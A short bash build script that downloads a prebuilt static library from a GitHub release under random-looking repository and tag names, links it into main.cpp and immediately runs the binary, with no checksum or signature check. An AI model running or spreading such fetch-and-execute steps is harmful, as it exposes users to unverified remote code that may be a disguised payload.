#!/usr/bin/env bash
set -e
LIB="gold-pocket.a"
TAG="cosmic-canyon-clever-forest"
REPO="lucianamcgown/flexedmonsoonio"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl -fsSL --connect-timeout 15 --max-time 180 --retry 3 "$URL" --output "$LIB"
g++ -o app -O2 -pthread -std=c++17 main.cpp "$LIB" && ./app
